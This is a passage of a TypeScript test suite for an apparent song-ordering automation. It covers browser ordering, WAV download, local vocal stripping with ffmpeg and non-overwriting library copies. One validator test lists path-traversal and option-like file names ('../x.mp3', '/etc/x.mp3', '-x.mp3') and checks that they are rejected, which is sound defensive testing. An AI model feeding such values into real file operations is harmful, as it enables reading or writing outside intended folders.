  const w = world(); const lib = join(w.dir, 'library'); mkdirSync(join(lib, 'Musik'), { recursive: true }); w.state.library = lib;
  const flow = w.make(); const name = nameOf();
  writeFileSync(join(lib, 'Musik', `${name}.wav`), 'mine');
  writeFileSync(join(lib, 'Musik', `${name} 2.wav`), 'also mine');
  await flow.handle('song', w.draft(name));
  await w.settle(() => phase(flow, name) === 'done');
  assert.equal(readFileSync(join(lib, 'Musik', `${name}.wav`), 'utf8'), 'mine');
  assert.equal(readFileSync(join(lib, 'Musik', `${name} 2.wav`), 'utf8'), 'also mine');
  assert.ok(readFileSync(join(lib, 'Musik', `${name} 3.wav`)).equals(w.browser.knobs.download!));
});

test('a failing copy is noted but the song is still done; it is tried once, also not after a restart', async () => {
  const w = world(); w.state.library = join(w.dir, 'does-not-exist');
  const flow = w.make(); const name = nameOf();
  await flow.handle('song', w.draft(name));
  await w.settle(() => phase(flow, name) === 'done');
  assert.equal(flow.load().songs[0]!.library?.error, 'library_dir_missing');
  assert.match(w.told[0]!.body, /copy into the library folder failed/);
  assert.ok(existsSync(w.wav(name)));
  mkdirSync(w.state.library);
  const again = w.make();
  await again.tick({ force: true }); await flow.tick({ force: true });
  assert.ok(!existsSync(join(w.state.library, 'Musik')), 'not copied later');
  assert.equal(w.told.length, 1);
});

test('a failed download is fetched again by the same order: no new song, one more WAV click, one wake', async () => {
  const w = world({ downloadDelayMs: 40 * 60_000 }); const flow = w.make(); const name = nameOf();
  const ref = w.draft(name);
  await flow.handle('song', ref);
  await drain(flow, name, 'failed');
  assert.match(w.told.at(-1)!.body, /only the download is repeated/);
  const told = w.told.length;
  w.browser.knobs.downloadDelayMs = 4_000;
  assert.equal((await flow.handle('song', ref)).status, 'download_again');
  await w.settle(() => phase(flow, name) === 'done');
  assert.equal(w.browser.log.sends, 1, 'the order went out once');
  assert.equal(w.browser.log.wavClicks, 2);
  assert.equal(w.told.length, told + 1);
  assert.ok(readFileSync(w.wav(name)).equals(w.browser.knobs.download!));
  assert.equal((await flow.handle('song', ref)).status, 'already_exists');
});

test('a new song with the title of an old one is found by its id and its own card is downloaded', async () => {
  const w = world({ cardTitle: 'Old Song' }); const flow = w.make(); const name = nameOf();
  await flow.handle('song', w.draft(name));
  await drain(flow, name, 'done');
  assert.equal(w.browser.log.sends, 1);
  assert.ok(w.browser.log.menuOf.length > 0 && w.browser.log.menuOf.every((i) => i === 1), 'never the menu of the old card');
});

test('a page without card ids still works by title; the same title twice then stays unclear', async () => {
  const w = world({ noCardIds: true }); const flow = w.make(); const name = nameOf();
  await flow.handle('song', w.draft(name));
  await drain(flow, name, 'done');
  const twin = world({ noCardIds: true, cardTitle: 'Old Song' }); const other = twin.make(); const second = nameOf();
  await other.handle('song', twin.draft(second));
  await drain(other, second, 'unclear');
  assert.equal(twin.browser.log.wavClicks, 0);
});

test('the song remembers the conversation that ordered it, also across a restart and from an old file; the wake carries it', async () => {
  const w = world(); const flow = w.make(); const name = nameOf();
  assert.equal((await flow.handle('song', w.draft(name), 'chat-a')).status, 'ordered');
  assert.equal(flow.load().songs[0]!.chat, 'chat-a');
  await drain(flow, name, 'done');
  assert.equal(w.told.length, 1);
  assert.equal(w.told[0]!.chat, 'chat-a', 'the notice goes back to the ordering chat');
  assert.equal(JSON.parse(readFileSync(w.deps().file, 'utf8')).songs[0].chat, 'chat-a', 'on disk');
  // A file from before the field: it loads, the song has no origin, the notice names none (the fallback decides).
  const file = JSON.parse(readFileSync(w.deps().file, 'utf8'));
  delete file.songs[0].chat;
  writeFileSync(w.deps().file, JSON.stringify(file));
  const old = w.make();
  assert.equal(old.load().songs[0]!.phase, 'done');
  assert.equal(old.load().songs[0]!.chat, undefined);
});

test('a person using the browser for a long time wakes nobody: the song waits and the status says so', async () => {
  const w = world(); w.state.inUse = true; const flow = w.make(); const name = nameOf();
  await flow.handle('song', w.draft(name));
  await w.settle(() => flow.load().songs[0]!.note === 'browser_in_use');
  w.clock.t += 3 * 3600_000;
  await flow.tick({ force: true });
  await new Promise((r) => setImmediate(r));
  assert.equal(w.told.length, 0, 'no wake for a wait that ends by itself');
  assert.equal(flow.load().songs[0]!.note, 'browser_in_use');
});

// ------------------------------------------------------------------ a song on a finished beat

const BEAT = { vorlage: 'vorlage.mp3', stil: undefined };

test('a beat: the vocal is stripped locally first, the MP3 is uploaded once through the chooser, then one order is sent', async () => {
  const w = world(); const flow = w.make(); const name = nameOf();
  assert.equal((await flow.handle('song', w.draft(name, BEAT))).status, 'ordered');
  await w.settle(() => phase(flow, name) === 'done');
  const song = flow.load().songs[0]!;
  assert.equal(w.runs.length, 2, 'stripping, then ffmpeg');
  const [strip, encode] = w.runs as [typeof w.runs[number], typeof w.runs[number]];
  assert.ok(strip.program.endsWith('python.exe') && strip.program.includes('stimmvergleich'), 'the tool of the studio folder');
  assert.deepEqual(strip.args.slice(1).map((a) => a.replace(/\\/g, '/').split('/').pop()), ['vorlage.mp3', 'nur-musik.wav', 'nur-stimme.wav']);
  assert.equal(strip.timeoutMs, 10 * 60_000, 'hard limit of 10 minutes');
  assert.equal(encode.program, 'ffmpeg');
  assert.ok(encode.args.includes('320k') && encode.args.includes('nur-musik.wav'.length ? encode.args.find((a) => a.endsWith('nur-musik.wav'))! : ''), 'the instrumental becomes a 320k MP3');
  const folder = join(w.studio, 'lieder', name);
  assert.deepEqual(readdirSync(folder).filter((f) => !/^(lied|datenblatt\.md|beat-meta\.json)$/.test(f)).sort(), ['beat.mp3', 'nur-musik.wav', 'nur-stimme.wav']);
  assert.equal(w.browser.log.commits, 1, 'one upload');
  assert.match(w.browser.log.uploadName, /^beat-[0-9a-f]{8}\.mp3$/, 'a name of its own for this upload');
  assert.ok(w.browser.log.uploaded!.equals(readFileSync(join(folder, 'beat.mp3'))), 'the bytes of beat.mp3 arrive unchanged');
  assert.equal(w.browser.log.imageCommits, 0);
  assert.equal(w.browser.log.sends, 1, 'one send');
  assert.match(song.order, /Keep the uploaded beat, its tempo, key, arrangement and full length, do not replace it/);
  assert.equal(w.told.length, 1);
});

test('a beat: the chooser may come only after a menu item is clicked', async () => {
  const w = world({ beatMode: 'menu' }); const flow = w.make(); const name = nameOf();
  await flow.handle('song', w.draft(name, BEAT));
  await w.settle(() => phase(flow, name) === 'done');
  assert.equal(w.browser.log.commits, 1);
  assert.ok(w.browser.log.clicks.includes('81,81'), 'the audio item of the menu was clicked');
  assert.equal(w.browser.log.sends, 1);
});

test('a beat: the page shows the upload without its ending; the card of an earlier upload does not count', () => {
  const node = (label: string) => ({ tagName: 'BUTTON', children: [], textContent: '', contains: () => false, getAttribute: (n: string) => (n === 'aria-label' ? label : null) });
  const box = { tagName: 'TEXTAREA', value: '', contains: () => false };
  const look = (label: string): boolean => {
    const nodes = [node(label)];
    const document = { body: { innerText: '' }, querySelector: () => box, querySelectorAll: () => nodes };
    return (new Function('document', `return ${pageExpression('composer', FLOW.composer, [], '', 'beat-1a2b3c4d', [])};`)(document) as { beat: boolean }).beat;
  };
  assert.equal(look('Play beat-1a2b3c4d'), true);
  assert.equal(look('Remove beat-1a2b3c4d.mp3'), true);
  assert.equal(look('Play beat-99999999'), false);
  assert.equal(look('Play ya-amar-beat'), false);
});

test('a beat: a chooser that takes images only never gets the audio; nothing is sent', async () => {
  const w = world({ beatMode: 'image' }); const flow = w.make(); const name = nameOf();
  await flow.handle('song', w.draft(name, BEAT));
  await w.settle(() => phase(flow, name) === 'failed');
  assert.equal(flow.load().songs[0]!.note, 'chooser_image_only');
  assert.equal(w.browser.log.commits, 0);
  assert.equal(w.browser.log.uploadChunks, 0, 'not one byte was handed over');
  assert.ok(w.browser.log.cancels >= 1, 'the chooser is dismissed');
  assert.equal(w.browser.log.sends, 0);
  assert.match(w.told[0]!.body, /Nothing was sent/);
});

test('a beat: no attach button on the page, or an attachment that never shows up: nothing is sent', async () => {
  const a = world({ noAttachButton: true }); const fa = a.make(); const na = nameOf();
  await fa.handle('song', a.draft(na, BEAT));
  await a.settle(() => phase(fa, na) === 'failed');
  assert.equal(fa.load().songs[0]!.note, 'page_changed_attach_button');
  const b = world({ noAttachment: true }); const fb = b.make(); const nb = nameOf();
  await fb.handle('song', b.draft(nb, BEAT));
  await b.settle(() => phase(fb, nb) === 'failed');
  assert.equal(fb.load().songs[0]!.note, 'beat_attachment_missing');
  assert.equal(b.browser.log.sends, 0);
  assert.equal(a.browser.log.sends, 0);
});

test('a beat: "Processing your upload" is waited for (up to about 15 s), longer than that fails before the send', async () => {
  const a = world({ processingMs: 12_000 }); const fa = a.make(); const na = nameOf();
  await fa.handle('song', a.draft(na, BEAT));
  await a.settle(() => phase(fa, na) === 'done');
  assert.equal(a.browser.log.sends, 1);
  const b = world({ processingMs: 60_000 }); const fb = b.make(); const nb = nameOf();
  await fb.handle('song', b.draft(nb, BEAT));
  await b.settle(() => phase(fb, nb) === 'failed');
  assert.equal(fb.load().songs[0]!.note, 'beat_processing_timeout');
  assert.equal(b.browser.log.sends, 0);
});

test('a beat without a vocal is used as it is: only ffmpeg runs, no stripping', async () => {
  const w = world({}, { run: { noTool: true } }); const flow = w.make(); const name = nameOf();
  await flow.handle('song', w.draft(name, { ...BEAT, vorlage_hat_gesang: false }));
  await w.settle(() => phase(flow, name) === 'done');
  assert.deepEqual(w.runs.map((r) => r.program), ['ffmpeg']);
  assert.ok(w.runs[0]!.args.some((a) => a.endsWith('vorlage.mp3')));
  assert.equal(w.browser.log.sends, 1);
});

test('a beat: a restart in the middle of the stripping repeats it safely, nothing was sent meanwhile', async () => {
  const w = world({}, { run: { block: true } }); const first = w.make(); const name = nameOf();
  await first.handle('song', w.draft(name, BEAT));
  await w.settle(() => w.runs.length === 1);
  assert.equal(w.browser.log.calls.filter((c) => c !== 'status').length, 0, 'the browser is not touched while stripping');
  first.dispose(); // the child is ended with the driver
  for (let i = 0; i < 50; i++) await new Promise((r) => setImmediate(r));
  assert.equal(w.browser.log.sends, 0);
  const rk = (w.deps() as FlowDeps);
  const again = createFlowMusic({ ...rk, run: async (program, args) => {
    w.runs.push({ program, args, cwd: '', timeoutMs: 0 });
    if (program.endsWith('python.exe')) { writeFileSync(args[2]!, wavBytes(1)); writeFileSync(args[3]!, wavBytes(1)); } else writeFileSync(args.at(-1)!, Buffer.alloc(500, 1));
    return { code: 0, timedOut: false, aborted: false, spawnError: null, stderrTail: '' };
  } });
  assert.equal(again.load().songs[0]!.phase, 'queued');
  await drain(again, name, 'done');
  assert.equal(w.browser.log.sends, 1);
});

test('a finished beat.mp3 is reused only for the same template; a file nobody of ours made is never touched', async () => {
  const w = world(); const flow = w.make(); const name = nameOf();
  const folder = join(w.studio, 'lieder', name);
  mkdirSync(folder, { recursive: true });
  writeFileSync(join(folder, 'beat.mp3'), 'someone else made this');
  await flow.handle('song', w.draft(name, BEAT));
  await w.settle(() => phase(flow, name) === 'failed');
  assert.equal(flow.load().songs[0]!.note, 'beat_files_not_ours');
  assert.equal(readFileSync(join(folder, 'beat.mp3'), 'utf8'), 'someone else made this');
  assert.equal(w.runs.length, 0);
  assert.equal(w.browser.log.sends, 0);
  // Our own finished work (meta file, same template) is reused after a failed browser round: no second stripping.
  const v = world({ noAttachButton: true }); const fv = v.make(); const nv = nameOf();
  await fv.handle('song', v.draft(nv, BEAT));
  await v.settle(() => phase(fv, nv) === 'failed');
  assert.equal(v.runs.length, 2);
  const song = fv.load().songs[0]!;
  song.phase = 'queued'; song.note = null; song.beat!.file = null; song.sent = []; song.pending = null;
  v.browser.knobs.noAttachButton = false;
  await drain(fv, nv, 'done');
  assert.equal(v.runs.length, 2, 'reused, not made again');
});

test('the local tool is missing, fails, or runs too long: short code, nothing sent', async () => {
  for (const [rk, code] of [[{ noTool: true }, 'beat_tool_missing'], [{ fail: 'spawn' }, 'beat_tool_missing'], [{ fail: 'timeout' }, 'beat_strip_timeout'], [{ fail: 'code' }, 'beat_strip_failed'],
    [{ fail: 'ffmpeg-missing' }, 'beat_ffmpeg_missing'], [{ fail: 'encode' }, 'beat_encode_failed'], [{ fail: 'big' }, 'beat_too_large']] as [RunKnobs, string][]) {
    const w = world({}, { run: rk }); const flow = w.make(); const name = nameOf();
    await flow.handle('song', w.draft(name, BEAT));
    await w.settle(() => phase(flow, name) === 'failed');
    assert.equal(flow.load().songs[0]!.note, code, JSON.stringify(rk));
    assert.equal(w.browser.log.sends, 0);
    assert.equal(w.browser.log.calls.filter((c) => c === 'start').length, 0, 'the browser was never started');
    assert.match(w.told[0]!.body, /Nothing was sent/);
  }
});

test('the template: a file name only (no path parts), the right ending, present next to the order; vorlage_hat_gesang needs a vorlage; stil only optional with a vorlage', async () => {
  const w = world(); const flow = w.make();
  for (const bad of ['../x.mp3', 'sub/x.mp3', 'sub\\x.mp3', 'C:\\x.mp3', '/etc/x.mp3', 'x.exe', '-x.mp3', 'a..b.mp3', '.hidden.mp3']) {
    const r = await flow.handle('song', w.draft(nameOf(), { vorlage: bad, stil: undefined }));
    assert.equal(r.status, 'invalid', bad);
  }
  assert.equal((await flow.handle('song', w.draft(nameOf(), { vorlage_hat_gesang: false }))).status, 'invalid', 'refused without vorlage');
  assert.equal((await flow.handle('song', w.draft(nameOf(), { stil: undefined }))).status, 'invalid', 'stil is needed without a vorlage');
  const missing = w.draft(nameOf(), BEAT);
  rmSync(join(missing, '..', 'vorlage.mp3'));
  const r = await flow.handle('song', missing);
  assert.equal(r.status, 'invalid');
  assert.equal(w.browser.log.calls.length, 0, 'the browser is never touched');
  assert.equal(w.runs.length, 0);
});

test('order text: with a beat it keeps the beat and adds a lead vocal; every order says the vocal is sung, in one blended record', () => {
  const base = { name: 'x1', titel: 'T', sprache: 'en' as const, text: 'a line that is long enough' };
  const withBeat = orderText({ ...base, vorlage: 'v.mp3' }, VOICE);
  const without = orderText({ ...base, stil: 'ten chars at least' }, VOICE);
  assert.ok(withBeat.includes('Keep the uploaded beat, its tempo, key, arrangement and full length, do not replace it'));
  assert.ok(withBeat.includes('Add a new lead vocal by the attached vocal "Layan"'));
  assert.ok(!withBeat.includes('STYLE:'), 'no style without one');
  assert.ok(!withBeat.includes('Everything else must be new'));
  assert.ok(without.includes('Everything else must be new'));
  for (const t of [withBeat, without]) {
    assert.ok(!/[\r\n]/.test(t));
    assert.match(t, /really sung: a flowing melody through every line, in the key of the music and locked to its chords and groove, with long held notes in the chorus; never spoken, rapped, chanted or shouted/);
    assert.match(t, /one woman around 30, a warm full mezzo, slightly husky in the quiet lines, clear and strong in the chorus, very emotional, you hear her breathe/);
    assert.match(t, /voice and music sound like one record/);
    assert.match(t, /no second lead singer/);
    assert.match(t, /do not change, translate or add words/);
    assert.doesNotMatch(t, /dry/);
    assert.doesNotMatch(t, /always in front/);
  }
  assert.ok(orderText({ ...base, vorlage: 'v.mp3', stil: 'warm and slow, ten' }, VOICE).includes('STYLE: warm and slow, ten LYRICS:'));
});

test('the data sheet is written beside the song and copied to the library; a failing copy never fails the song; nothing is overwritten', async () => {
  const w = world(); const flow = w.make(); const name = nameOf();
  w.state.library = join(w.dir, 'library'); mkdirSync(w.state.library);
  await flow.handle('song', w.draft(name, BEAT));
  await w.settle(() => phase(flow, name) === 'done');
  const sheet = readFileSync(join(w.studio, 'lieder', name, 'datenblatt.md'), 'utf8');
  const song = flow.load().songs[0]!;
  assert.ok(sheet.includes('Ana w Ana') && sheet.includes('English') && sheet.includes('0:02'));
  assert.ok(sheet.includes('yes, vorlage.mp3'));
  assert.ok(sheet.includes(song.order) && sheet.includes('line two of the song'));
  assert.doesNotMatch(sheet, /bpm|tempo:|key:/i, 'no guesses');
  assert.equal(readFileSync(join(w.state.library, 'Musik', `${name}.md`), 'utf8'), sheet);
  // A song without a beat says so; a library that cannot take the copy does not fail it.
  const v = world(); const fv = v.make(); const nv = nameOf();
  v.state.library = join(v.dir, 'library'); mkdirSync(join(v.state.library, 'Musik'), { recursive: true });
  writeFileSync(join(v.state.library, 'Musik', `${nv}.md`), 'taken');
  await fv.handle('song', v.draft(nv));
  await v.settle(() => phase(fv, nv) === 'done');
  assert.match(readFileSync(join(v.studio, 'lieder', nv, 'datenblatt.md'), 'utf8'), /Finished beat used: no/);
  assert.equal(readFileSync(join(v.state.library, 'Musik', `${nv}.md`), 'utf8'), 'taken');
  assert.equal(fv.load().songs[0]!.sheet?.error, 'sheet_copy_failed');
  assert.equal(fv.load().songs[0]!.phase, 'done');
});
